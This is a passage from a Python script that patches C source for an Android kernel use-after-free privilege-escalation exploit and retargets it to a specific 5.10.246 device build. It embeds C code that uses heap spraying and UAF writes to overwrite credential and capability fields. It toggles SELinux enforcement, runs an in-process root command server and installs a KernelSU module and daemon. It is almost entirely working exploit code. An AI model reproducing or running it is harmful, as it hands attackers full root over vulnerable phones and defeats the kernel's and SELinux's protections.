            (void)direct_uaf_write(R + 0x32, spray_n, spread_ms);
            spray_drain();
        }
        if ((caps[0] & 0x000000000000000eULL) != 0x000000000000000eULL ||
            need_prm) {
            (void)direct_uaf_write(R + 0x36, spray_n, spread_ms);
            spray_drain();
        }
        if ((caps[0] & 0x0000000e00050000ULL) != 0x0000000e00050000ULL) {
            (void)direct_uaf_write(R + 0x3a, spray_n, spread_ms);
            spray_drain();
            fired_w2 = 1;
        }
        if ((caps[0] & 0x0005000000000000ULL) != 0x0005000000000000ULL ||
            (caps[1] & 0xffffULL) != 0x0eULL || fired_w2) {
            (void)direct_uaf_write(R + 0x3e, spray_n, spread_ms);
            spray_drain();
        }
        /* The real uid/gid must match euid/egid, or exec treats the
         * transition as setid-like and cancels ambient: 5.10's
         * __is_setuid() compares new->euid with old->uid (the real uid).
         * The +0x4 zero store also clears gid; +0x18 clears egid (and
         * fsuid, already 0). */
        if (caps[3] != 0) {
            (void)direct_uaf_write_syn(R + 0x4, spray_n, spread_ms);
            spray_drain();
        }
        if (caps[5] != 0) {
            (void)direct_uaf_write_syn(R + 0x18, spray_n, spread_ms);
            spray_drain();
        }
        memset(caps, 0, sizeof(caps));
        if (write(go, "C", 1) != 1 || read_full(st, caps, sizeof(caps)) != 0)
            break;
        printf("[*] cap_effective=%#llx cap_bnd=%#llx cap_permitted=%#llx "
               "ruid=%llu rgid=%llu egid=%llu\n",
               (unsigned long long)caps[0], (unsigned long long)caps[1],
               (unsigned long long)caps[2], (unsigned long long)caps[3],
               (unsigned long long)caps[4], (unsigned long long)caps[5]);
        if (caps[0] == 0x0005000e0005000eULL &&
            (caps[1] & 0xffffULL) == 0x0eULL &&
            (caps[2] & caps[0]) == caps[0] &&
            caps[3] == 0 && caps[4] == 0 && caps[5] == 0)
            caps_ok = 1;
    }
'''


def die(msg):
    print("[-] patch: " + msg, file=sys.stderr)
    sys.exit(1)


def main():
    os.makedirs(DST, exist_ok=True)
    for rel, name in FILES:
        shutil.copyfile(os.path.join(REF, rel), os.path.join(DST, name))

    path = os.path.join(DST, "exp.c")
    text = open(path).read()

    for old, new in REPL:
        n = text.count(old)
        if n != 1:
            die("expected exactly 1 occurrence, got %d: %r" % (n, old[:70]))
        text = text.replace(old, new)

    # Main dispatch: rootserver + leak + trace subcommands.
    anchor = "    if (argc > 1 && !strcmp(argv[1], \"wait\"))\n        return wait_child_main();\n"
    if text.count(anchor) != 1:
        die("wait-child anchor not found")
    text = text.replace(anchor, anchor + LEAK_CMD)

    # Root command server source.
    fanchor = "/* Final stage of the oracle child: run one diagnostic exec, prove the"
    if text.count(fanchor) != 1:
        die("child_final_stage anchor not found")
    text = text.replace(fanchor, ROOTSERVER_CODE + fanchor)

    # The final stage no longer execs a shell: the patched process becomes
    # the command server in-process, so update the stale comment.
    old_comment = r'''/* Final stage of the oracle child: run one diagnostic exec, prove the
 * in-process credential, then hand the shell init-owned fds and exec it.
 * Returns only if execl() fails; the caller exits. */'''
    new_comment = r'''/* Final stage of the oracle child: run one diagnostic exec, prove the
 * in-process credential, restore Enforcing and serve root commands in this
 * same task (no exec, so the patched CapEff survives). */'''
    if text.count(old_comment) != 1:
        die("child_final_stage comment not found")
    text = text.replace(old_comment, new_comment)

    # Multi-candidate avc_node collector.
    fstart = text.index("static unsigned long long trace_avc_ptr")
    fend_marker = "\n    return last;\n}\n"
    fend = text.index(fend_marker, fstart) + len(fend_marker)
    text = text[:fstart] + AVC_FN + text[fend:]

    # Child B stage: prewarmed opens + all candidates.
    bstart = text.index("        } else if (c == 'B') {")
    bend = text.index("        } else if (c == 'R') {", bstart)
    text = text[:bstart] + B_BLOCK + text[bend:]

    # Parent AVC stage: patch candidates newest-first, hard failure path.
    astart = text.index("    int avc_ok = 0;\n")
    aend = text.index(r'    printf("[+] avc: shell setenforce granted\n");',
                      astart)
    text = text[:astart] + AVC_PARENT + text[aend:]

    if text.count(CAPS_FAIL_OLD) != 1:
        die("caps failure block not found")
    text = text.replace(CAPS_FAIL_OLD, CAPS_FAIL_NEW)

    if text.count(C_REPORT_OLD) != 1:
        die("child cap report block not found")
    text = text.replace(C_REPORT_OLD, C_REPORT_NEW)

    if text.count(CAPS_LOOP_OLD) != 1:
        die("parent caps loop not found")
    text = text.replace(CAPS_LOOP_OLD, CAPS_LOOP_NEW)

    if text.count(STEP6_OLD) != 1:
        die("step 6 block not found")
    text = text.replace(STEP6_OLD, STEP6_NEW)

    if text.count(STEP9_OLD) != 1:
        die("step 9 block not found")
    text = text.replace(STEP9_OLD, STEP9_NEW)

    # Final stage: restore Enforcing and enter the root command server
    # in-process.  mksh drops euid when euid != uid, and any exec would
    # recompute CapEff against the 0xe bounding set.
    old_exec = r'''    execl("/system/bin/sh", "sh", "-c",
          "id; echo ---; getenforce; echo ---; "
          "cat /proc/self/attr/current; echo ---; "
          "grep -E '^(Uid|Gid|CapInh|CapPrm|CapEff|CapBnd):' "
          "/proc/self/status",
          (char *)NULL);
'''
    new_exec = r'''    /* Restore Enforcing: with KSU disabled the reference's post-finit_module
     * restore never runs.  fsuid is 0 and the AVC node is permissive, so the
     * owner-DAC open and the security:setenforce check stay allowed. */
    {
        int ef = open("/sys/fs/selinux/enforce", O_WRONLY);

        if (ef >= 0) {
            (void)!write(ef, "1", 1);
            close(ef);
        }
    }
    /* Serve root commands from this very process: do not exec.  execl()
     * would recompute the capability sets against cap_bset=0xe and the
     * server would lose CapEff, so call the loop in-process instead.  This
     * task already has euid/fsuid 0 and CapEff=0x0005000e0005000e; its
     * SELinux context and open fds stay valid.  rootserver_main() only
     * returns on quit or the 300 s TTL. */
    rootserver_main();
    _exit(0);
'''
    if text.count(old_exec) != 1:
        die("child_final sh execl block not found")
    text = text.replace(old_exec, new_exec)

    # ksu_preprepare_module is already guarded inside AVC_PARENT (the whole
    # AVC stage was replaced above), so only the child call remains here.

    kchild = "    ksu_child_stage();\n"
    if text.count(kchild) != 1:
        die("ksu_child_stage call not found")
    text = text.replace(kchild, "#ifndef DITING_NO_KSU\n" + kchild + "#endif\n")

    # diting KSU symbol table / module defaults (REPORT section 6.3).
    syms_old = '"/data/local/tmp/ko-syms-5.15.178.txt"'
    syms_new = '"/data/local/tmp/ko-syms-5.10.246-diting.txt"'
    if text.count(syms_old) != 2:
        die("exp syms default occurrences: %d" % text.count(syms_old))
    text = text.replace(syms_old, syms_new)

    usage_old = r'''        "  Needs /data/local/tmp/ksu-a13.ko and the 5.15.178 symbol table\n"
        "  (default /data/local/tmp/ko-syms-5.15.178.txt, --syms overrides).\n",'''
    usage_new = r'''        "  Needs /data/local/tmp/ksu-a12.ko and the 5.10.246 symbol table\n"
        "  (default /data/local/tmp/ko-syms-5.10.246-diting.txt, --syms overrides).\n",'''
    if text.count(usage_old) != 1:
        die("exp usage block not found")
    text = text.replace(usage_old, usage_new)

    open(path, "w").write(text)

    # --- ksu_boot.c: diting defaults + pre-extracted libksud.so ----------
    kp = os.path.join(DST, "ksu_boot.c")
    k = open(kp).read()
    kold = '#define KSU_SYMS_DEFAULT "/data/local/tmp/ko-syms-5.15.178.txt"'
    knew = '#define KSU_SYMS_DEFAULT "/data/local/tmp/ko-syms-5.10.246-diting.txt"'
    if k.count(kold) != 1:
        die("ksu_boot syms default not found")
    k = k.replace(kold, knew)

    kold = '#define KSU_KO_DEFAULT   "/data/local/tmp/ksu-a13.ko"'
    knew = '#define KSU_KO_DEFAULT   "/data/local/tmp/ksu-a12.ko"'
    if k.count(kold) != 1:
        die("ksu_boot ko default not found")
    k = k.replace(kold, knew)

    kold = '#define KSU_KSud         "/data/adb/ksud"'
    knew = (kold + '\n'
            '#define KSU_KSDSRC       "/data/local/tmp/libksud.so"')
    if k.count(kold) != 1:
        die("ksu_boot ksud define not found")
    k = k.replace(kold, knew)

    ksud_old = r'''    if (file_size(KSU_KSud) > 0) {
        (void)set_ksu_label(KSU_KSud);
        return 0;
    }
    if (find_manager_apk(apk, sizeof apk) != 0) {'''
    ksud_new = r'''    if (file_size(KSU_KSud) > 0) {
        (void)set_ksu_label(KSU_KSud);
        return 0;
    }
    /* diting: run.sh pushes the official v3.3.1 libksud.so so the userspace
     * can be installed even when no manager APK is present. */
    if (file_size(KSU_KSDSRC) > 0) {
        if (copy_file(KSU_KSDSRC, KSU_KSud, 0755) != 0) {
            printf("[-] ksu: cannot copy %s\n", KSU_KSDSRC);
            return -1;
        }
        return set_ksu_label(KSU_KSud);
    }
    if (find_manager_apk(apk, sizeof apk) != 0) {'''
    if k.count(ksud_old) != 1:
        die("ksu_boot ensure_ksud block not found")
    k = k.replace(ksud_old, ksud_new)
    open(kp, "w").write(k)

    # vuln_precheck: add the diting release.
    pv = os.path.join(DST, "vuln_precheck.h")
    v = open(pv).read()
    old = '    "5.15.178-android13-8-00021-g6f2f96be86b9-ab13729987",\n'
    if v.count(old) != 1:
        die("vuln_precheck known[] entry not found")
    v = v.replace(old, old +
                  '    /* diting 5.10.246 vendor build (Redmi K50 Ultra). */\n'
                  '    "5.10.246-android12-9-00021-gc9ff65e4f0d7-ab15866348",\n')
    open(pv, "w").write(v)

    print("[+] patched source written to", DST)


if __name__ == "__main__":
    main()
